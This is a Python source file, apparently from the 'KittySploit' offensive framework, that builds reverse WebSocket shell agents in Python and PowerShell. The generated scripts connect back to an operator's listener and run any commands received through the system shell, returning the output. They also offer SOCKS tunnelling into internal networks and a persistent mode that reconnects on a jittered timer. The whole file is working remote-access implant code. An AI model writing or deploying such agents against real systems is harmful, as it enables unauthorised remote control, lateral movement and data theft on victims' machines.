#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Stdlib Python / PowerShell reverse WebSocket shell agents for listeners/web/websocket."""


def _normalize_path(path: str) -> str:
    p = str(path or "/ws").strip() or "/ws"
    return p if p.startswith("/") else "/" + p


def build_python_websocket_shell_agent(
    host: str,
    port: int,
    *,
    path: str = "/ws",
    use_ssl: bool = False,
    shell: str = "",
    persistent: bool = False,
    reconnect_base: float = 15.0,
    jitter_percent: float = 25.0,
) -> str:
    """Return a Python 3 script (stdlib only) matching ClassicShell line protocol."""
    host = str(host)
    port = int(port)
    path = _normalize_path(path)
    scheme = "wss" if use_ssl else "ws"
    shell = str(shell or "").strip()
    persistent = bool(persistent)
    reconnect_base = max(1.0, float(reconnect_base))
    jitter_percent = max(0.0, float(jitter_percent))

    outer = ""
    indent = ""
    if persistent:
        outer = f"""
import random,time
while True:
  try:
""".rstrip()
        # Four spaces: body lives under ``while`` + ``try``
        indent = "    "

    inner = f"""
{indent}import base64,os,socket,ssl,struct,subprocess,threading,time
{indent}HOST={host!r};PORT={port};PATH={path!r};SCHEME={scheme!r};SHELL={shell!r}
{indent}def _shell():
{indent}  if SHELL: return SHELL
{indent}  return 'cmd.exe' if os.name=='nt' else '/bin/sh'
{indent}def _ws_connect():
{indent}  raw=socket.create_connection((HOST,PORT),timeout=20)
{indent}  try:
{indent}    raw.setsockopt(socket.SOL_SOCKET,socket.SO_KEEPALIVE,1)
{indent}  except Exception:
{indent}    pass
{indent}  if SCHEME=='wss':
{indent}    ctx=ssl.create_default_context(); raw=ctx.wrap_socket(raw,server_hostname=HOST)
{indent}  key=base64.b64encode(os.urandom(16)).decode()
{indent}  req=(
{indent}    'GET '+PATH+' HTTP/1.1\\r\\nHost: '+HOST+':'+str(PORT)+'\\r\\nUpgrade: websocket\\r\\n'
{indent}    'Connection: Upgrade\\r\\nSec-WebSocket-Key: '+key+'\\r\\nSec-WebSocket-Version: 13\\r\\n\\r\\n'
{indent}  )
{indent}  raw.sendall(req.encode())
{indent}  data=b''
{indent}  while b'\\r\\n\\r\\n' not in data:
{indent}    chunk=raw.recv(4096)
{indent}    if not chunk: raise OSError('ws handshake closed')
{indent}    data+=chunk
{indent}  if b'101' not in data.split(b'\\r\\n',1)[0]:
{indent}    raise OSError('ws handshake failed: '+data.split(b'\\r\\n',1)[0].decode('latin1','replace'))
{indent}  return raw
{indent}def _mask(data):
{indent}  m=os.urandom(4); return m+bytes(b^m[i%4] for i,b in enumerate(data))
{indent}def _send(sock,data,binary=False):
{indent}  if isinstance(data,str): data=data.encode('utf-8')
{indent}  n=len(data); opc=0x82 if binary else 0x81; hdr=bytearray([opc])
{indent}  if n<126: hdr.append(0x80|n)
{indent}  elif n<65536: hdr.append(0x80|126); hdr+=struct.pack('!H',n)
{indent}  else: hdr.append(0x80|127); hdr+=struct.pack('!Q',n)
{indent}  sock.sendall(bytes(hdr)+_mask(data))
{indent}def _send_reply(sock,data,chunk=48000):
{indent}  if not data:
{indent}    _send(sock,b'[empty]\\n',binary=True); return
{indent}  for i in range(0,len(data),chunk):
{indent}    _send(sock,data[i:i+chunk],binary=True)
{indent}def _recv(sock):
{indent}  def r(n):
{indent}    b=b''
{indent}    while len(b)<n:
{indent}      c=sock.recv(n-len(b))
{indent}      if not c: raise OSError('closed')
{indent}      b+=c
{indent}    return b
{indent}  h=r(2); opcode=h[0]&0x0f; ln=h[1]&0x7f; masked=bool(h[1]&0x80)
{indent}  if ln==126: ln=struct.unpack('!H',r(2))[0]
{indent}  elif ln==127: ln=struct.unpack('!Q',r(8))[0]
{indent}  mask=r(4) if masked else b''
{indent}  payload=r(ln)
{indent}  if masked: payload=bytes(payload[i]^mask[i%4] for i in range(len(payload)))
{indent}  if opcode==0x8: raise OSError('ws close')
{indent}  if opcode==0x9: _send_pong(sock,payload); return _recv(sock)
{indent}  return payload
{indent}def _service_ws(sock):
{indent}  import select
{indent}  try:
{indent}    r,_,_=select.select([sock],[],[],0)
{indent}    if not r:
{indent}      return None
{indent}    return _recv(sock)
{indent}  except Exception:
{indent}    return 'closed'
{indent}def _run_command(sock,cmd,sh):
{indent}  if os.name=='nt':
{indent}    p=subprocess.Popen(['cmd.exe','/c',cmd],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
{indent}  else:
{indent}    p=subprocess.Popen([sh,'-c',cmd],stdout=subprocess.PIPE,stderr=subprocess.PIPE)
{indent}  while p.poll() is None:
{indent}    ev=_service_ws(sock)
{indent}    if ev=='closed':
{indent}      try: p.kill()
{indent}      except Exception: pass
{indent}      raise OSError('ws closed during command')
{indent}    time.sleep(0.05)
{indent}  out=(p.stdout.read() or b'')+(p.stderr.read() or b'')
{indent}  if not out: out=('exit %s\\n'%p.returncode).encode()
{indent}  return out
{indent}def _send_pong(sock,data):
{indent}  n=len(data); hdr=bytearray([0x8a])
{indent}  if n<126: hdr.append(0x80|n)
{indent}  else: hdr.append(0x80|126); hdr+=struct.pack('!H',n)
{indent}  sock.sendall(bytes(hdr)+_mask(data))
{indent}_g_ks_tunnels={{}}
{indent}_g_ks_lock=threading.Lock()
{indent}def _ks_rid(rid):
{indent}  return str(rid or '')[:8].ljust(8,'0')
{indent}def _ks_send_tunnel(sock,rid,data):
{indent}  rb=_ks_rid(rid).encode('ascii','replace')[:8]
{indent}  _send(sock,b'KS'+rb+(data or b''),binary=True)
{indent}def _ks_remote_pump(sock,rid,remote):
{indent}  try:
{indent}    while True:
{indent}      chunk=remote.recv(8192)
{indent}      if not chunk: break
{indent}      _ks_send_tunnel(sock,rid,chunk)
{indent}  except Exception: pass
{indent}  finally:
{indent}    try: remote.close()
{indent}    except Exception: pass
{indent}    with _g_ks_lock:
{indent}      _g_ks_tunnels.pop(_ks_rid(rid),None)
{indent}def _ks_handle_line(sock,line):
{indent}  if not line.startswith('~KS~socks|'): return False
{indent}  parts=line.split('|')
{indent}  if len(parts)<3: return True
{indent}  op=parts[1].strip().lower()
{indent}  if op=='open' and len(parts)>=5:
{indent}    rid=_ks_rid(parts[2]); host=parts[3]; port=int(parts[4])
{indent}    try:
{indent}      rem=socket.create_connection((host,port),timeout=30)
{indent}      try: rem.settimeout(0.5)
{indent}      except Exception: pass
{indent}      with _g_ks_lock:
{indent}        old=_g_ks_tunnels.pop(rid,None)
{indent}        if old:
{indent}          try: old.close()
{indent}          except Exception: pass
{indent}        _g_ks_tunnels[rid]=rem
{indent}      threading.Thread(target=_ks_remote_pump,args=(sock,rid,rem),daemon=True).start()
{indent}      _send(sock,'SOCKS_OPEN|'+rid+'\\n')
{indent}    except Exception as e:
{indent}      _send(sock,'SOCKS_FAIL|'+rid+'|'+str(e)[:120]+'\\n')
{indent}    return True
{indent}  if op=='close' and len(parts)>=3:
{indent}    rid=_ks_rid(parts[2])
{indent}    with _g_ks_lock:
{indent}      rem=_g_ks_tunnels.pop(rid,None)
{indent}    if rem:
{indent}      try: rem.close()
{indent}      except Exception: pass
{indent}    return True
{indent}  return True
{indent}def _ks_handle_binary(sock,payload):
{indent}  if len(payload)<10 or payload[:2]!=b'KS': return False
{indent}  rid=_ks_rid(payload[2:10].decode('ascii','replace'))
{indent}  data=payload[10:]
{indent}  with _g_ks_lock:
{indent}    rem=_g_ks_tunnels.get(rid)
{indent}  if not rem: return True
{indent}  if not data:
{indent}    try: rem.close()
{indent}    except Exception: pass
{indent}    with _g_ks_lock:
{indent}      _g_ks_tunnels.pop(rid,None)
{indent}    return True
{indent}  try:
{indent}    rem.sendall(data)
{indent}  except Exception:
{indent}    with _g_ks_lock:
{indent}      _g_ks_tunnels.pop(rid,None)
{indent}  return True
{indent}sock=_ws_connect()
{indent}sh=_shell()
{indent}_send(sock,'KittySploit WebSocket shell ready\\n')
{indent}while True:
{indent}  try:
{indent}    msg=_recv(sock)
{indent}  except Exception:
{indent}    break
{indent}  if len(msg)>=10 and msg[:2]==b'KS':
{indent}    _ks_handle_binary(sock,msg); continue
{indent}  cmd=msg.decode('utf-8','replace').strip('\\r\\n')
{indent}  if not cmd: continue
{indent}  if _ks_handle_line(sock,cmd): continue
{indent}  if cmd.lower() in ('exit','quit'): break
{indent}  try:
{indent}    out=_run_command(sock,cmd,sh)
{indent}  except Exception as e:
{indent}    out=('ERROR:%s\\n'%e).encode()
{indent}  _send_reply(sock,out)
{indent}try: sock.close()
{indent}except Exception: pass
""".strip("\n")

    if persistent:
        tail = f"""
  except Exception:
    pass
  base={reconnect_base}; pct={jitter_percent}
  delta=int(base*(pct/100.0)) if pct>0 else 0
  delay=base+random.uniform(-delta,delta) if delta else base
  time.sleep(max(1.0,delay))
""".rstrip()
        return (outer + "\n" + inner + "\n" + tail).strip()

    return inner.strip()


def build_powershell_websocket_shell_agent(
    host: str,
    port: int,
    *,
    path: str = "/ws",
    use_ssl: bool = False,
    persistent: bool = False,
    reconnect_base: float = 15.0,
    jitter_percent: float = 25.0,
) -> str:
    """PowerShell agent using ClientWebSocket (Windows)."""
    path = _normalize_path(path)
    scheme = "wss" if use_ssl else "ws"
    url = f"{scheme}://{host}:{int(port)}{path}"
    persistent = bool(persistent)
    reconnect_base = max(1.0, float(reconnect_base))
    jitter_percent = max(0.0, float(jitter_percent))

    core = f"""
$ErrorActionPreference='SilentlyContinue'
$u=[Uri]'{url}'
function Invoke-WsShell {{
  $ws=New-Object Net.WebSockets.ClientWebSocket
  $cts=New-Object Threading.CancellationTokenSource
  $ws.ConnectAsync($u,$cts.Token).Wait()
  function Send-Text([string]$t){{
    $bytes=[Text.Encoding]::UTF8.GetBytes($t)
    $seg=New-Object ArraySegment[byte] -ArgumentList @(,$bytes)
    $ws.SendAsync($seg,[Net.WebSockets.WebSocketMessageType]::Text,$true,$cts.Token).Wait()
  }}
  function Recv-Text(){{
    $buf=New-Object byte[] 65536
    $seg=New-Object ArraySegment[byte] -ArgumentList @(,$buf)
    $ms=New-Object IO.MemoryStream
    do {{
      $r=$ws.ReceiveAsync($seg,$cts.Token).Result
      $ms.Write($buf,0,$r.Count)
    }} while(-not $r.EndOfMessage)
    if($r.MessageType -eq [Net.WebSockets.WebSocketMessageType]::Close){{ return $null }}
    return [Text.Encoding]::UTF8.GetString($ms.ToArray())
  }}
  Send-Text "KittySploit WebSocket shell ready`n"
  while($ws.State -eq [Net.WebSockets.WebSocketState]::Open){{
    $cmd=Recv-Text
    if($null -eq $cmd){{ break }}
    $cmd=$cmd.Trim()
    if(-not $cmd){{ continue }}
    if($cmd -match '^(exit|quit)$'){{ break }}
    try {{
      $out=(cmd.exe /c $cmd 2>&1 | Out-String)
      if(-not $out){{ $out='[empty]' }}
    }} catch {{
      $out='ERROR:'+$_.Exception.Message
    }}
    Send-Text $out
  }}
  try {{ $ws.CloseAsync([Net.WebSockets.WebSocketCloseStatus]::NormalClosure,'bye',$cts.Token).Wait() }} catch {{}}
}}
""".strip()

    if persistent:
        return (
            core
            + f"""
while ($true) {{
  try {{ Invoke-WsShell }} catch {{ }}
  $base={reconnect_base}; $pct={jitter_percent}
  $delta = if ($pct -gt 0) {{ [int]($base * ($pct/100.0)) }} else {{ 0 }}
  $delay = if ($delta -gt 0) {{ $base + (Get-Random -Minimum (-$delta) -Maximum ($delta+1)) }} else {{ $base }}
  if ($delay -lt 1) {{ $delay = 1 }}
  Start-Sleep -Seconds $delay
}}
""".strip()
        )
    return core + "\nInvoke-WsShell"